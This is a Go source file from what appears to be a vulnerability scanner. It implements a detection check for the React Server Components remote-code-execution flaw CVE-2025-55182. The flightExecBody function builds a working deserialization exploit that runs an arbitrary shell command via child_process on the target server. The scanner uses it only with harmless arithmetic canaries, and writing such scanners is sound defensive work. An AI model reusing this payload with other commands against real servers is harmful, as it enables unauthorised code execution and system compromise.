package activescan

import (
	"context"
	"encoding/json"
	"fmt"
	"math/rand"
	"strconv"
	"strings"
	"sync"

	"github.com/vexar/vexar/internal/intruder"
	"github.com/vexar/vexar/internal/pool"
	"github.com/vexar/vexar/internal/scanner"
)

// react2ShellCheck is the Phase-20 slice: CVE-2025-55182 React Server
// Components RCE detection. Two tiers, both without destructive payloads:
// a safe side-channel probe (vulnerable deserialization crashes with a
// flight digest error) and an execution canary (echo of a*b via the
// well-known _prefix gadget; success surfaces in X-Action-Redirect).
var react2ShellCheck = Check{
	ID:          "react2shell",
	Title:       "React Server Components RCE (React2Shell)",
	VulnClass:   "deserialization-rce",
	Severity:    scanner.Critical,
	React2Shell: true,
	Contexts:    []intruder.PayloadContext{intruder.CtxRaw},
	Groups: []ProbeGroup{
		{Level: 1, Role: "r2s-safe", Payloads: []string{"safe"}},
		{Level: 2, Role: "r2s-exec", Payloads: []string{"rce-unix", "rce-windows"}},
	},
	Analyze: nil,
}

const rscBoundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"

func rscPart(field, value string) string {
	return "--" + rscBoundary + "\r\nContent-Disposition: form-data; name=\"" + field + "\"\r\n\r\n" + value + "\r\n"
}

// buildFlightSafeBody is the side-channel probe (no code execution):
// field 1 = {}, field 0 = ["$1:aa:aa"].
func buildFlightSafeBody() string {
	return rscPart("1", "{}") + rscPart("0", `["$1:aa:aa"]`) + "--" + rscBoundary + "--"
}

// flightExecBody builds the execution canary: the _prefix gadget runs
// `cmd` and smuggles the output into a redirect digest.
func flightExecBody(cmd string) string {
	prefix := fmt.Sprintf("var res=process.mainModule.require('child_process').execSync('%s').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});", cmd)
	part0Obj := map[string]any{
		"then":   "$1:__proto__:then",
		"status": "resolved_model",
		"reason": -1,
		"value":  "{\"then\":\"$B1337\"}",
		"_response": map[string]any{
			"_prefix":   prefix,
			"_chunks":   "$Q2",
			"_formData": map[string]any{"get": "$1:constructor:constructor"},
		},
	}
	part0, _ := json.Marshal(part0Obj)
	return rscPart("0", string(part0)) + rscPart("1", `"$@0"`) + rscPart("2", "[]") + "--" + rscBoundary + "--"
}

// buildRSCRequest rewrites the seed into a Server Function POST carrying
// the multipart flight body.
func buildRSCRequest(seed SeedRequest, body string) []byte {
	head, _, _ := strings.Cut(string(seed.Raw), "\r\n\r\n")
	lines := strings.Split(strings.ReplaceAll(head, "\r\n", "\n"), "\n")
	target := requestTarget(seed.Raw)
	if i := strings.IndexByte(target, '?'); i >= 0 {
		target = target[:i]
	}
	if target == "" {
		target = "/"
	}
	kept := []string{"POST " + target + " HTTP/1.1"}
	for _, line := range lines[1:] {
		key, _, ok := strings.Cut(line, ":")
		if !ok {
			continue
		}
		switch strings.ToLower(strings.TrimSpace(key)) {
		case "content-length", "content-type", "transfer-encoding", "next-action":
			continue
		}
		kept = append(kept, line)
	}
	kept = append(kept,
		"Next-Action: x",
		"X-Nextjs-Request-Id: "+randToken("rsc"),
		"X-Nextjs-Html-Request-Id: "+randToken("rsc"),
		"Content-Type: multipart/form-data; boundary="+rscBoundary,
		fmt.Sprintf("Content-Length: %d", len(body)),
	)
	return []byte(strings.Join(kept, "\r\n") + "\r\n\r\n" + body)
}

func rscMitigated(r *ProbeResult) bool {
	if r == nil || r.Flow == nil {
		return false
	}
	server := strings.ToLower(r.Flow.Response.Headers.Get("Server"))
	if strings.Contains(server, "vercel") || strings.Contains(server, "netlify") {
		return true
	}
	return r.Flow.Response.Headers.Get("Netlify-Vary") != ""
}

func (r *Runner) runReact2ShellCheck(ctx context.Context, limiter *pool.Limiter, task *Task, mu *sync.Mutex, plan seedPlan, chk Check, maxLevel int) {
	pt := InsertionPoint{Location: "request", Name: "request", Context: intruder.CtxRaw}
	baseDigest := plan.base != nil && plan.base.Flow != nil && strings.Contains(bodyOf(plan.base), `E{"digest"`)

	// Tier A: safe side-channel (deserialization reached & crashed).
	if maxLevel >= 1 && !baseDigest {
		body := buildFlightSafeBody()
		resp := r.send(ctx, limiter, plan.seed, buildRSCRequest(plan.seed, body), "safe")
		mu.Lock()
		task.Done++
		mu.Unlock()
		r.progress(task)
		if resp != nil && resp.Flow != nil && statusOf(resp) == 500 && strings.Contains(bodyOf(resp), `E{"digest"`) && !rscMitigated(resp) {
			r.emitConfidence(task, mu, plan, pt, chk,
				"React2Shell side-channel: flight safe-check probe reached vulnerable deserialization (500 with flight digest error, absent from baseline) — CVE-2025-55182 likely present.", "firm")
		}
	}

	// Tier B: execution canary with randomized operands.
	if maxLevel >= 2 {
		a := 1000 + rand.Intn(99000)
		b := 1000 + rand.Intn(99000)
		product := strconv.Itoa(a * b)
		cmds := []struct {
			id  string
			cmd string
		}{
			{"rce-unix", fmt.Sprintf("echo $((%d*%d))", a, b)},
			{"rce-windows", fmt.Sprintf("powershell -c \\\"%d*%d\\\"", a, b)},
		}
		for _, c := range cmds {
			if ctx.Err() != nil {
				return
			}
			body := flightExecBody(c.cmd)
			resp := r.send(ctx, limiter, plan.seed, buildRSCRequest(plan.seed, body), c.id)
			mu.Lock()
			task.Done++
			mu.Unlock()
			r.progress(task)
			if resp == nil || resp.Flow == nil {
				continue
			}
			redirect := resp.Flow.Response.Headers.Get("X-Action-Redirect")
			if redirect != "" && strings.Contains(redirect, "a="+product) {
				r.emitConfidence(task, mu, plan, pt, chk,
					"React2Shell RCE confirmed (CVE-2025-55182): execution canary "+fmt.Sprintf("%d*%d", a, b)+" produced "+product+" in X-Action-Redirect "+strconv.Quote(redirect)+".", "certain")
				return
			}
		}
	}
}
